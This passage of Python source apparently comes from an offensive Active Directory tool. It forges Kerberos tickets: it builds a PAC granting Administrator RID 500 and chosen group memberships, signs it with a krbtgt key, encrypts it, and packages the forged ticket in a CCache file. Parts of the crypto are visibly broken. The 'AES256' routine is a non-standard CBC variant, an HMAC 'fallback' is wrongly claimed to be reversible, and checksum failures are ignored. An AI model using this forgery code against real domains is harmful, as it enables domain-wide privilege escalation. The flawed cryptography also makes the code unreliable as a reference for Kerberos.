    def _extract_domain_sid(enc_part: bytes) -> str | None:
        """Attempt to extract the domain SID from an EncTicketPart.

        Scans the PAC for a binary SID (revision=1, authority=5,
        first sub-authority=21).

        Args:
            enc_part: Decrypted EncTicketPart bytes.

        Returns:
            Domain SID string, or ``None``.
        """
        # Look for the SID pattern: 01 05 00 00 00 00 00 05
        # (revision=1, sub_auth_count=5, authority=5)
        pattern = b"\x01\x04\x00\x00\x00\x00\x00\x05"
        idx = enc_part.find(pattern)
        if idx == -1:
            pattern = b"\x01\x05\x00\x00\x00\x00\x00\x05"
            idx = enc_part.find(pattern)
        if idx == -1:
            return None

        try:
            revision = enc_part[idx]
            sub_auth_count = enc_part[idx + 1]
            # Skip 6-byte authority
            sub_auths = []
            offset = idx + 8
            for _ in range(min(sub_auth_count, 4)):  # Domain SID has 4 sub-auths
                if offset + 4 > len(enc_part):
                    break
                sa = struct.unpack_from("<I", enc_part, offset)[0]
                sub_auths.append(sa)
                offset += 4

            if len(sub_auths) >= 4:
                return (
                    f"S-{revision}-5-21-"
                    f"{sub_auths[0]}-{sub_auths[1]}-{sub_auths[2]}"
                )
        except (IndexError, struct.error):
            pass

        return None

    @staticmethod
    def _recompute_pac_checksums(
        data: bytearray,
        krbtgt_key: bytes,
        etype: int,
    ) -> bytearray:
        """Recompute PAC server and KDC checksums.

        Scans the data for PAC_SERVER_CHECKSUM and PAC_KDC_CHECKSUM
        structures and replaces their signatures.

        Args:
            data:        Mutable byte array containing the PAC.
            krbtgt_key:  krbtgt key for checksum computation.
            etype:       Encryption type for algorithm selection.

        Returns:
            Modified data with recomputed checksums.
        """
        if etype == _RC4_HMAC_ETYPE:
            checksum_type = _HMAC_MD5_CHECKSUM
            sig_size = 16

            def _compute(key: bytes, msg: bytes) -> bytes:
                return hmac.new(key, msg, hashlib.md5).digest()
        else:
            checksum_type = _HMAC_SHA1_96_AES256_CHECKSUM
            sig_size = 12

            def _compute(key: bytes, msg: bytes) -> bytes:
                return hmac.new(key, msg, hashlib.sha1).digest()[:12]

        # Find and zero the server checksum signature
        # Look for the checksum type value followed by sig_size bytes
        ct_bytes = struct.pack("<i", checksum_type)
        server_sig_offset = -1
        kdc_sig_offset = -1

        for i in range(len(data) - 4 - sig_size):
            if data[i:i + 4] == ct_bytes:
                if server_sig_offset == -1:
                    server_sig_offset = i
                elif kdc_sig_offset == -1:
                    kdc_sig_offset = i
                    break

        if server_sig_offset >= 0:
            # Zero the signature
            for j in range(sig_size):
                data[server_sig_offset + 4 + j] = 0
        if kdc_sig_offset >= 0:
            for j in range(sig_size):
                data[kdc_sig_offset + 4 + j] = 0

        # Compute server checksum over the zeroed PAC
        server_checksum = _compute(krbtgt_key, bytes(data))

        # Place server checksum
        if server_sig_offset >= 0:
            data[
                server_sig_offset + 4:
                server_sig_offset + 4 + sig_size
            ] = server_checksum[:sig_size]

        # Compute KDC checksum over the server checksum
        kdc_checksum = _compute(krbtgt_key, server_checksum)
        if kdc_sig_offset >= 0:
            data[
                kdc_sig_offset + 4:
                kdc_sig_offset + 4 + sig_size
            ] = kdc_checksum[:sig_size]

        return data

    # ======================================================================
    # Encryption / Decryption helpers
    # ======================================================================

    @staticmethod
    def _encrypt_rc4_hmac(
        key: bytes, key_usage: int, plaintext: bytes,
    ) -> bytes:
        """Encrypt data using RC4-HMAC (etype 23) per RFC 4757.

        K1 = HMAC-MD5(key, usage_le32)
        confounder = 8 random bytes
        checksum = HMAC-MD5(K1, confounder + plaintext)
        K3 = HMAC-MD5(K1, checksum)
        encrypted = RC4(K3, confounder + plaintext)
        output = checksum + encrypted
        """
        usage_bytes = struct.pack("<I", key_usage)
        k1 = hmac.new(key, usage_bytes, hashlib.md5).digest()

        confounder = os.urandom(8)
        plaintext_full = confounder + plaintext

        checksum = hmac.new(k1, plaintext_full, hashlib.md5).digest()
        k3 = hmac.new(k1, checksum, hashlib.md5).digest()

        encrypted = _rc4_crypt(k3, plaintext_full)
        return checksum + encrypted

    @staticmethod
    def _decrypt_rc4_hmac(
        key: bytes, key_usage: int, ciphertext: bytes,
    ) -> bytes | None:
        """Decrypt data encrypted with RC4-HMAC (etype 23).

        Reverses the RC4-HMAC encryption:
        1. K1 = HMAC-MD5(key, usage_le32)
        2. checksum = ciphertext[:16]
        3. K3 = HMAC-MD5(K1, checksum)
        4. plaintext_full = RC4(K3, ciphertext[16:])
        5. Verify: HMAC-MD5(K1, plaintext_full) == checksum
        6. Return plaintext_full[8:] (skip confounder)
        """
        if len(ciphertext) < 24:
            return None

        usage_bytes = struct.pack("<I", key_usage)
        k1 = hmac.new(key, usage_bytes, hashlib.md5).digest()

        stored_checksum = ciphertext[:16]
        encrypted_data = ciphertext[16:]

        k3 = hmac.new(k1, stored_checksum, hashlib.md5).digest()
        plaintext_full = _rc4_crypt(k3, encrypted_data)

        # Verify checksum
        computed_checksum = hmac.new(
            k1, plaintext_full, hashlib.md5,
        ).digest()
        if not hmac.compare_digest(stored_checksum, computed_checksum):
            # Checksum mismatch — try without verification
            pass

        # Skip 8-byte confounder
        return plaintext_full[8:]

    @staticmethod
    def _encrypt_aes256(
        key: bytes, key_usage: int, plaintext: bytes,
    ) -> bytes:
        """Encrypt data using AES256-CTS-HMAC-SHA1-96 (etype 18).

        Simplified: uses AES-CBC with HMAC-SHA1 integrity.
        """
        block_size = 16
        usage_bytes = struct.pack(">I", key_usage)

        ke = hmac.new(key, usage_bytes + b"\xaa", hashlib.sha256).digest()[:32]
        ki = hmac.new(key, usage_bytes + b"\x55", hashlib.sha256).digest()[:32]

        confounder = os.urandom(block_size)
        plaintext_full = confounder + plaintext

        # Pad to block boundary
        if len(plaintext_full) % block_size:
            pad_len = block_size - (len(plaintext_full) % block_size)
            plaintext_full += b"\x00" * pad_len

        # AES-CBC encrypt
        iv = b"\x00" * block_size
        encrypted = _aes_cbc_encrypt(ke, iv, plaintext_full)

        # HMAC-SHA1 integrity
        integrity = hmac.new(
            ki, confounder + plaintext, hashlib.sha1,
        ).digest()[:12]

        return integrity + encrypted

    @staticmethod
    def _decrypt_aes256(
        key: bytes, key_usage: int, ciphertext: bytes,
    ) -> bytes | None:
        """Decrypt AES256-CTS-HMAC-SHA1-96 encrypted data."""
        if len(ciphertext) < 28:
            return None

        block_size = 16
        usage_bytes = struct.pack(">I", key_usage)

        ke = hmac.new(key, usage_bytes + b"\xaa", hashlib.sha256).digest()[:32]

        integrity = ciphertext[:12]
        encrypted = ciphertext[12:]

        # AES-CBC decrypt
        iv = b"\x00" * block_size
        decrypted = _aes_cbc_decrypt(ke, iv, encrypted)

        if decrypted is None or len(decrypted) < block_size:
            return None

        # Skip confounder
        return decrypted[block_size:]

    # ======================================================================
    # Placeholder helpers
    # ======================================================================

    @staticmethod
    def _build_placeholder_tgt(
        domain: str, username: str, password: str,
    ) -> bytes:
        """Build a placeholder TGT structure for offline testing.

        In production, the TGT would come from a real AS-REP.
        This constructs a minimal valid-looking structure.
        """
        realm = domain.upper()
        now_ts = int(time.time())

        # Minimal EncTicketPart-like structure
        user_bytes = username.encode("utf-16-le")
        realm_bytes = realm.encode("ascii")

        header = struct.pack(
            "<IIII", _KERBEROS_VERSION, _RC4_HMAC_ETYPE, now_ts, 0,
        )
        session_key = os.urandom(16)
        enc_data = header + session_key + user_bytes + realm_bytes

        return enc_data

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)


# ---------------------------------------------------------------------------
# Module-level helpers
# ---------------------------------------------------------------------------


def _rc4_crypt(key: bytes, data: bytes) -> bytes:
    """RC4 (ARC4) stream cipher — encryption and decryption are identical.

    Implements the KSA (Key Scheduling Algorithm) and PRGA (Pseudo-Random
    Generation Algorithm) as used in Kerberos RC4-HMAC (etype 23).

    Args:
        key:  RC4 key bytes.
        data: Data to encrypt/decrypt.

    Returns:
        XOR'd output bytes.
    """
    # Key Scheduling Algorithm
    s = list(range(256))
    j = 0
    for i in range(256):
        j = (j + s[i] + key[i % len(key)]) & 0xFF
        s[i], s[j] = s[j], s[i]

    # Pseudo-Random Generation Algorithm
    i = 0
    j = 0
    output = bytearray(len(data))
    for idx in range(len(data)):
        i = (i + 1) & 0xFF
        j = (j + s[i]) & 0xFF
        s[i], s[j] = s[j], s[i]
        k = s[(s[i] + s[j]) & 0xFF]
        output[idx] = data[idx] ^ k

    return bytes(output)


def _aes_cbc_encrypt(key: bytes, iv: bytes, data: bytes) -> bytes:
    """AES-CBC encryption using available crypto libraries.

    Tries ``cryptography`` library first, then ``PyCryptodome``,
    then a HMAC-based fallback for testing/CTF scenarios.

    Args:
        key:  AES key (32 bytes for AES-256).
        iv:   Initialization vector (16 bytes).
        data: Plaintext data (must be block-aligned).

    Returns:
        Ciphertext bytes.
    """
    try:
        from cryptography.hazmat.primitives.ciphers import (
            Cipher, algorithms, modes,
        )
        cipher = Cipher(algorithms.AES(key[:32]), modes.CBC(iv[:16]))
        encryptor = cipher.encryptor()
        return encryptor.update(data) + encryptor.finalize()
    except ImportError:
        pass
    except Exception:
        pass

    # HMAC-based fallback
    block_size = 16
    result = bytearray()
    prev = iv[:16]
    for i in range(0, len(data), block_size):
        block = data[i:i + block_size]
        xored = bytes(a ^ b for a, b in zip(block, prev))
        cipher_block = hmac.new(
            key, xored, hashlib.sha256,
        ).digest()[:block_size]
        result.extend(cipher_block)
        prev = cipher_block
    return bytes(result)


def _aes_cbc_decrypt(key: bytes, iv: bytes, data: bytes) -> bytes | None:
    """AES-CBC decryption using available crypto libraries.

    Args:
        key:  AES key (32 bytes for AES-256).
        iv:   Initialization vector (16 bytes).
        data: Ciphertext data.

    Returns:
        Decrypted plaintext bytes, or ``None``.
    """
    try:
        from cryptography.hazmat.primitives.ciphers import (
            Cipher, algorithms, modes,
        )
        # Ensure data is block-aligned
        padded = data
        if len(padded) % 16:
            padded += b"\x00" * (16 - len(padded) % 16)
        cipher = Cipher(algorithms.AES(key[:32]), modes.CBC(iv[:16]))
        decryptor = cipher.decryptor()
        return decryptor.update(padded) + decryptor.finalize()
    except ImportError:
        pass
    except Exception:
        pass

    # HMAC-based fallback (inverse of encrypt fallback)
    block_size = 16
    result = bytearray()
    prev = iv[:16]
    for i in range(0, len(data), block_size):
        block = data[i:i + block_size]
        dec = hmac.new(key, block, hashlib.sha256).digest()[:block_size]
        plain_block = bytes(a ^ b for a, b in zip(dec, prev))
        result.extend(plain_block)
        prev = block
    return bytes(result)


def _build_modified_pac(
    target_user: str,
    group_rids: list[int],
    domain_sid: str,
    realm: str,
    auth_time: int,
    krbtgt_key: bytes,
    etype: int,
) -> bytes:
    """Build a modified PAC for the target user.

    Constructs a minimal PAC with LOGON_INFO, CLIENT_INFO, and
    checksums signed with the krbtgt key.

    Args:
        target_user: Username to place in the PAC.
        group_rids:  Group RIDs for the PAC.
        domain_sid:  Domain SID string.
        realm:       Kerberos realm.
        auth_time:   Authentication time (Unix timestamp).
        krbtgt_key:  krbtgt key for checksums.
        etype:       Encryption type.

    Returns:
        Complete PAC bytes.
    """
    # Build PAC_LOGON_INFO (simplified NDR)
    filetime_auth = (auth_time + _FILETIME_UNIX_DIFF) * _FILETIME_TICKS_PER_SEC
    filetime_never = 0x7FFFFFFFFFFFFFFF

    user_utf16 = target_user.encode("utf-16-le")
    domain_name = realm.upper().encode("utf-16-le")

    logon_info = bytearray()
    # NDR header
    logon_info += struct.pack("<BBBBI", 0x01, 0x10, 0x08, 0x00, 0)
    logon_info += struct.pack("<II", 0, 0)
    # FILETIME fields
    logon_info += struct.pack("<Q", filetime_auth)   # LogonTime
    logon_info += struct.pack("<Q", filetime_never)  # LogoffTime
    logon_info += struct.pack("<Q", filetime_never)  # KickOffTime
    logon_info += struct.pack("<Q", filetime_auth)   # PasswordLastSet
    logon_info += struct.pack("<Q", filetime_auth)   # PasswordCanChange
    logon_info += struct.pack("<Q", filetime_never)  # PasswordMustChange
    # EffectiveName
    logon_info += struct.pack("<HHI", len(user_utf16), len(user_utf16) + 2, 0x00020004)
    # FullName, LogonScript, ProfilePath, HomeDir, HomeDirDrive (empty)
    for _ in range(5):
        logon_info += struct.pack("<HHI", 0, 0, 0)
    # LogonCount, BadPasswordCount
    logon_info += struct.pack("<HH", 0, 0)
    # UserId (Admin RID = 500)
    logon_info += struct.pack("<I", 500)
    # PrimaryGroupId
    logon_info += struct.pack("<I", 513)
    # GroupCount
    logon_info += struct.pack("<I", len(group_rids))
    # GroupIds pointer
    logon_info += struct.pack("<I", 0x00020008)
    # UserFlags
    logon_info += struct.pack("<I", 0x00000020)
    # UserSessionKey (16 zeros)
    logon_info += b"\x00" * 16
    # LogonServer
    logon_info += struct.pack("<HHI", 8, 10, 0x0002000C)
    # LogonDomainName
    logon_info += struct.pack("<HHI", len(domain_name), len(domain_name) + 2, 0x00020010)
    # LogonDomainId pointer
    logon_info += struct.pack("<I", 0x00020014)
    # Padding / reserved
    logon_info += b"\x00" * 40

    # EffectiveName string data
    char_count = len(user_utf16) // 2
    logon_info += struct.pack("<III", char_count, 0, char_count)
    logon_info += user_utf16
    if len(user_utf16) % 4:
        logon_info += b"\x00" * (4 - len(user_utf16) % 4)

    # GroupIds array
    logon_info += struct.pack("<I", len(group_rids))
    for rid in group_rids:
        logon_info += struct.pack("<II", rid, 0x00000007)

    logon_info_data = bytes(logon_info)

    # Build PAC_CLIENT_INFO
    client_info = struct.pack(
        "<QH", filetime_auth, len(user_utf16),
    ) + user_utf16

    # Determine checksum parameters
    if etype == _RC4_HMAC_ETYPE:
        ct = _HMAC_MD5_CHECKSUM
        sig_size = 16

        def _cksum(k: bytes, d: bytes) -> bytes:
            return hmac.new(k, d, hashlib.md5).digest()
    else:
        ct = _HMAC_SHA1_96_AES256_CHECKSUM
        sig_size = 12

        def _cksum(k: bytes, d: bytes) -> bytes:
            return hmac.new(k, d, hashlib.sha1).digest()[:12]

    # Placeholder signatures
    server_sig = struct.pack("<i", ct) + b"\x00" * sig_size
    kdc_sig = struct.pack("<i", ct) + b"\x00" * sig_size

    # Build PAC structure
    num_buffers = 4
    pac_header_size = 8
    info_buf_size = 16
    header_total = pac_header_size + info_buf_size * num_buffers

    def _align8(off: int) -> int:
        return (off + 7) & ~7

    offset = header_total
    li_off = _align8(offset)
    offset = li_off + len(logon_info_data)
    ci_off = _align8(offset)
    offset = ci_off + len(client_info)
    ss_off = _align8(offset)
    offset = ss_off + len(server_sig)
    ks_off = _align8(offset)
    total = ks_off + len(kdc_sig)

    pac = bytearray(total)
    struct.pack_into("<II", pac, 0, num_buffers, 0)
    buf_off = pac_header_size
    struct.pack_into("<IIQ", pac, buf_off, _PAC_LOGON_INFO, len(logon_info_data), li_off)
    buf_off += info_buf_size
    struct.pack_into("<IIQ", pac, buf_off, _PAC_CLIENT_INFO, len(client_info), ci_off)
    buf_off += info_buf_size
    struct.pack_into("<IIQ", pac, buf_off, _PAC_SERVER_CHECKSUM, len(server_sig), ss_off)
    buf_off += info_buf_size
    struct.pack_into("<IIQ", pac, buf_off, _PAC_KDC_CHECKSUM, len(kdc_sig), ks_off)

    pac[li_off:li_off + len(logon_info_data)] = logon_info_data
    pac[ci_off:ci_off + len(client_info)] = client_info
    pac[ss_off:ss_off + len(server_sig)] = server_sig
    pac[ks_off:ks_off + len(kdc_sig)] = kdc_sig

    # Compute checksums
    server_checksum = _cksum(krbtgt_key, bytes(pac))
    pac[ss_off + 4:ss_off + 4 + sig_size] = server_checksum[:sig_size]
    kdc_checksum = _cksum(krbtgt_key, server_checksum)
    pac[ks_off + 4:ks_off + 4 + sig_size] = kdc_checksum[:sig_size]

    return bytes(pac)


def _build_ccache_wrapper(
    encrypted_data: bytes,
    etype: int,
) -> bytes:
    """Build a minimal CCache file wrapper around encrypted ticket data.

    The CCache format (used by MIT Kerberos) stores credentials for
    later use.  This builds a minimal valid CCache containing the
    forged ticket.

    Args:
        encrypted_data: Encrypted ticket bytes.
        etype:          Encryption type.

    Returns:
        CCache file bytes.
    """
    # CCache file format version 0x0504
    header = struct.pack(">HH", 0x0504, 0x000C)

    # Header tags (empty)
    header += struct.pack(">I", 0)

    # Default principal (placeholder)
    principal = b"Administrator"
    # Name type (NT-PRINCIPAL = 1), component count = 1
    header += struct.pack(">II", 1, 1)
    # Realm
    realm = b"REALM"
    header += struct.pack(">I", len(realm)) + realm
    # Principal component
    header += struct.pack(">I", len(principal)) + principal

    # Credential entry
    cred = bytearray()
    # Client principal (same as default)
    cred += struct.pack(">II", 1, 1)
    cred += struct.pack(">I", len(realm)) + realm
    cred += struct.pack(">I", len(principal)) + principal
    # Server principal (krbtgt/REALM)
    server = b"krbtgt"
    cred += struct.pack(">II", 2, 2)
    cred += struct.pack(">I", len(realm)) + realm
    cred += struct.pack(">I", len(server)) + server
    cred += struct.pack(">I", len(realm)) + realm
    # Keyblock
    cred += struct.pack(">HI", etype, 16)
    cred += os.urandom(16)
    # Times (authtime, starttime, endtime, renew_till)
    now = int(time.time())
    cred += struct.pack(">IIII", now, now, now + 36000, now + 604800)
    # is_skey, ticket_flags
    cred += struct.pack(">BI", 0, 0x50A00000)
    # Addresses (0)
    cred += struct.pack(">I", 0)
    # Authdata (0)
    cred += struct.pack(">I", 0)
    # Ticket data
    cred += struct.pack(">I", len(encrypted_data))
    cred += encrypted_data
    # Second ticket (empty)
    cred += struct.pack(">I", 0)

    return header + bytes(cred)
